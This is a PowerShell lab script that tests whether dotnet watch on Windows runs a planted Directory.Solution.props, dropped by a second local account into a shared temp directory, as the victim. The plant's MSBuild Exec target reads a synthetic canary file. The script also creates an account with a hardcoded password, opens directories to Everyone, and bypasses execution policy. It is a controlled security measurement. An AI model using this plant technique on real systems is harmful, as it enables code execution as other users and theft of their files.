#!/usr/bin/env pwsh
# Inert, sanitized Windows platform arm for a build-context lab (no CVE/case identifiers, synthetic canaries only).
# Purpose: measure on a real Windows host (a) whether the dotnet-watch generated-solution build really runs from
# %TEMP%\dotnet-watch-* , (b) whether a second local account can plant the build-configuration file in the
# victim's per-user %TEMP% (expected: ACL-denied -> default Windows not affected), and (c) whether a shared temp
# root (TEMP pointed at a directory both accounts can write) makes the planted configuration execute as the victim.
$ErrorActionPreference = 'Continue'
$ProgressPreference = 'SilentlyContinue'
$env:DOTNET_CLI_TELEMETRY_OPTOUT = '1'
$env:DOTNET_NOLOGO = '1'

function Say($m) { Write-Output "V02-WIN $m" }

$base = 'C:\v02'
$repo = "$base\repo"
$shared = "$base\shared"
$dn = "$base\dn"
Remove-Item -Recurse -Force $base -ErrorAction SilentlyContinue
New-Item -ItemType Directory -Force $base, $repo, $shared, $dn | Out-Null
New-Item -ItemType Directory -Force "$repo\App", "$repo\Lib", "$repo\Lib2", "$repo\Lib3" | Out-Null
Say "start host=$env:COMPUTERNAME user=$env:USERNAME os=$([System.Environment]::OSVersion.VersionString) temp=$($env:TEMP)"

# --- SDK 11.0.101 from the official install channel (same fixed train measured on Linux/macOS)
Invoke-WebRequest -Uri 'https://dot.net/v1/dotnet-install.ps1' -OutFile "$base\dotnet-install.ps1" -UseBasicParsing
& "$base\dotnet-install.ps1" -Version 11.0.101 -InstallDir $dn -NoPath | Out-Null
$env:PATH = "$dn;$env:PATH"
$sdkver = (dotnet --version)
Say "sdk=$sdkver"

# --- trusted multi-project repository (ordinary developer project, nothing untrusted)
Set-Content "$repo\Lib\Lib.csproj" '<Project Sdk="Microsoft.NET.Sdk"><PropertyGroup><TargetFramework>net11.0</TargetFramework></PropertyGroup></Project>'
Set-Content "$repo\Lib\Lib.cs" 'namespace Lib { public static class Lib { public static string Message() => "lib"; } }'
Set-Content "$repo\Lib2\Lib2.csproj" '<Project Sdk="Microsoft.NET.Sdk"><PropertyGroup><TargetFramework>net11.0</TargetFramework></PropertyGroup></Project>'
Set-Content "$repo\Lib2\Lib2.cs" 'namespace Lib2 { public static class Lib2 { public static string Message() => "lib2"; } }'
Set-Content "$repo\Lib3\Lib3.csproj" '<Project Sdk="Microsoft.NET.Sdk"><PropertyGroup><TargetFramework>net11.0</TargetFramework></PropertyGroup></Project>'
Set-Content "$repo\Lib3\Lib3.cs" 'namespace Lib3 { public static class Lib3 { public static string Message() => "lib3"; } }'
Set-Content "$repo\App\App.csproj" @'
<Project Sdk="Microsoft.NET.Sdk"><PropertyGroup><OutputType>Exe</OutputType><TargetFramework>net11.0</TargetFramework></PropertyGroup>
<ItemGroup><ProjectReference Include="../Lib/Lib.csproj" /></ItemGroup></Project>
'@
Set-Content "$repo\App\Program.cs" 'System.Console.WriteLine($"tick {Lib.Lib.Message()}");'

# --- second local Windows account (the attacker principal) + shared temp root
$pwPlain = 'V02-Synthetic-Pass-42!'
$sec = ConvertTo-SecureString $pwPlain -AsPlainText -Force
if (-not (Get-LocalUser -Name 'v02other' -ErrorAction SilentlyContinue)) {
    New-LocalUser -Name 'v02other' -Password $sec -PasswordNeverExpires -AccountNeverExpires | Out-Null
}
icacls $shared /grant 'Everyone:(OI)(CI)F' /t | Out-Null
icacls $base /grant 'Everyone:(OI)(CI)R' | Out-Null
Say "accounts v02other-created=$(if (Get-LocalUser -Name 'v02other' -ErrorAction SilentlyContinue) {'yes'} else {'no'})"

# --- victim-only synthetic canary in the victim's own per-user %TEMP%
$victimTemp = $env:TEMP
$canary = Join-Path $victimTemp 'v02-canary.txt'
Set-Content -Path $canary -Value 'V02-WIN-CANARY-4c1d9e'
icacls $canary /inheritance:r /grant:r "$($env:USERNAME):(R)" | Out-Null
Say "victim-temp=$victimTemp canary=$canary"

# --- plant template (one ordinary MSBuild file): executes as the identity of the generated-solution build
$plantBody = @"
<Project>
  <Target Name="V02WinProbe" BeforeTargets="Build;Restore">
    <Exec Command="cmd /c (echo V02-WIN-PROPS user=%USERNAME% cwd=%CD% temp=%TEMP% &amp; type &quot;$canary&quot;) &gt;&gt; $shared\v02-exec.log 2&gt;&amp;1" ContinueOnError="true" />
  </Target>
</Project>
"@
Set-Content -Path "$base\plant-template.props" -Value $plantBody

# --- attacker-side helper: attempts the victim per-user %TEMP% and the shared temp root
$attackerPs1 = @'
param([string]$VictimTemp,[string]$Shared,[string]$Template)
$out = "$Shared\attacker-write.txt"
"attacker-user=$env:USERNAME" | Out-File -Append $out
try {
  Set-Content -Path (Join-Path $VictimTemp 'Directory.Solution.props') -Value '<Project/>' -ErrorAction Stop
  "victim-per-user-temp-write=ALLOWED" | Out-File -Append $out
} catch { "victim-per-user-temp-write=DENIED type=$($_.Exception.GetType().Name)" | Out-File -Append $out }
try {
  Copy-Item -Path $Template -Destination (Join-Path $Shared 'Directory.Solution.props') -ErrorAction Stop
  "shared-temp-plant-write=ALLOWED" | Out-File -Append $out
} catch { "shared-temp-plant-write=DENIED type=$($_.Exception.GetType().Name)" | Out-File -Append $out }
'@
Set-Content -Path "$base\attacker-write.ps1" -Value $attackerPs1
icacls "$base\attacker-write.ps1" /grant 'Everyone:(R)' | Out-Null
icacls "$base\plant-template.props" /grant 'Everyone:(R)' | Out-Null

# run the helper AS the second account (real second local principal, not a simulation)
$cred = New-Object System.Management.Automation.PSCredential ('v02other', (ConvertTo-SecureString $pwPlain -AsPlainText -Force))
$p = Start-Process -FilePath 'powershell.exe' -Credential $cred -Wait -PassThru -WindowStyle Hidden `
    -ArgumentList @('-NoProfile', '-ExecutionPolicy', 'Bypass', '-File', "$base\attacker-write.ps1", '-VictimTemp', $victimTemp, '-Shared', $shared, '-Template', "$base\plant-template.props")
Say "attacker-helper-exit=$($p.ExitCode)"
Get-Content "$shared\attacker-write.txt" -ErrorAction SilentlyContinue | ForEach-Object { Say "attacker-write $_" }

function Start-Watch([string]$log, [hashtable]$extraEnv) {
    foreach ($k in $extraEnv.Keys) { Set-Item -Path "Env:$k" -Value $extraEnv[$k] }
    $err = "$log.err"
    $proc = Start-Process -FilePath 'dotnet' -ArgumentList @('watch', '--non-interactive', '--verbose') `
        -WorkingDirectory "$repo\App" -RedirectStandardOutput $log -RedirectStandardError $err -PassThru -WindowStyle Hidden
    return $proc
}
function Wait-Log([string]$log, [string]$pattern, [int]$secs) {
    for ($i = 0; $i -lt $secs; $i++) {
        if ((Test-Path $log) -and (Select-String -Path $log -Pattern $pattern -SimpleMatch -Quiet)) { return $i }
        Start-Sleep -Seconds 1
    }
    return -1
}
function Trigger-Edit() {
    Set-Content "$repo\App\App.csproj" @'
<Project Sdk="Microsoft.NET.Sdk"><PropertyGroup><OutputType>Exe</OutputType><TargetFramework>net11.0</TargetFramework></PropertyGroup>
<ItemGroup><ProjectReference Include="../Lib/Lib.csproj" /><ProjectReference Include="../Lib2/Lib2.csproj" /><ProjectReference Include="../Lib3/Lib3.csproj" /></ItemGroup></Project>
'@
    Set-Content "$repo\App\Program.cs" 'System.Console.WriteLine($"tick {Lib.Lib.Message()} {Lib2.Lib2.Message()} {Lib3.Lib3.Message()}");'
}

# --- arm A: DEFAULT Windows TEMP (per-user). Attacker could not write the victim %TEMP%.
Say "arm=default-temp start"
$logA = "$base\watch-default.log"
$procA = Start-Watch $logA @{}
$s = Wait-Log $logA 'tick' 120
Say "arm=default-temp startup=$s"
Trigger-Edit
$s = Wait-Log $logA 'tick lib lib2 lib3' 120
Start-Sleep -Seconds 3
$b = Select-String -Path $logA -Pattern 'Building ' -SimpleMatch | Select-Object -First 3 | ForEach-Object { $_.Line }
$b | ForEach-Object { Say "arm=default-temp build-line $_" }
Stop-Process -Id $procA.Id -Force -ErrorAction SilentlyContinue
$execA = if (Test-Path "$shared\v02-exec.log") { (Get-Content "$shared\v02-exec.log" | Measure-Object -Line).Lines } else { 0 }
Say "arm=default-temp exec_lines=$execA (expected 0)  rebuild=$s"

# --- arm B: SHARED temp root (TEMP/TMP pointed at a directory both accounts can write)
Say "arm=shared-temp start"
Remove-Item "$shared\v02-exec.log" -ErrorAction SilentlyContinue
$logB = "$base\watch-shared.log"
$procB = Start-Watch $logB @{ TEMP = $shared; TMP = $shared }
$s = Wait-Log $logB 'tick' 120
Say "arm=shared-temp startup=$s"
Trigger-Edit
$s = Wait-Log $logB 'tick lib lib2 lib3' 150
Start-Sleep -Seconds 3
Select-String -Path $logB -Pattern 'Building ' -SimpleMatch | Select-Object -First 3 | ForEach-Object { Say "arm=shared-temp build-line $($_.Line)" }
Stop-Process -Id $procB.Id -Force -ErrorAction SilentlyContinue
$execB = if (Test-Path "$shared\v02-exec.log") { Get-Content "$shared\v02-exec.log" } else { @('NO-EXEC') }
$execB | ForEach-Object { Say "arm=shared-temp exec $_" }
Say "arm=shared-temp exec_lines=$(@($execB).Count) (expected >0)"
Say "attacker-reads-shared-exec-as-other-user=measured-below"
$p2 = Start-Process -FilePath 'powershell.exe' -Credential $cred -Wait -PassThru -WindowStyle Hidden `
    -ArgumentList @('-NoProfile', '-Command', "Get-Content '$shared\v02-exec.log' -ErrorAction SilentlyContinue | Select-Object -First 2")
Say "attacker-helper-read-exit=$($p2.ExitCode)"

# --- control: no plant in the shared temp root (same shared-TEMP watch)
Say "arm=shared-temp-control start"
Remove-Item "$shared\Directory.Solution.props" -ErrorAction SilentlyContinue
Remove-Item "$shared\v02-exec.log" -ErrorAction SilentlyContinue
# restore pristine repo
Set-Content "$repo\App\App.csproj" @'
<Project Sdk="Microsoft.NET.Sdk"><PropertyGroup><OutputType>Exe</OutputType><TargetFramework>net11.0</TargetFramework></PropertyGroup>
<ItemGroup><ProjectReference Include="../Lib/Lib.csproj" /></ItemGroup></Project>
'@
Set-Content "$repo\App\Program.cs" 'System.Console.WriteLine($"tick {Lib.Lib.Message()}");'
$logC = "$base\watch-control.log"
$procC = Start-Watch $logC @{ TEMP = $shared; TMP = $shared }
$s = Wait-Log $logC 'tick' 120
Trigger-Edit
$s = Wait-Log $logC 'tick lib lib2 lib3' 150
Start-Sleep -Seconds 3
Stop-Process -Id $procC.Id -Force -ErrorAction SilentlyContinue
$execC = if (Test-Path "$shared\v02-exec.log") { (Get-Content "$shared\v02-exec.log" | Measure-Object -Line).Lines } else { 0 }
Say "arm=shared-temp-control exec_lines=$execC (expected 0) rebuild=$s"
Say "done"
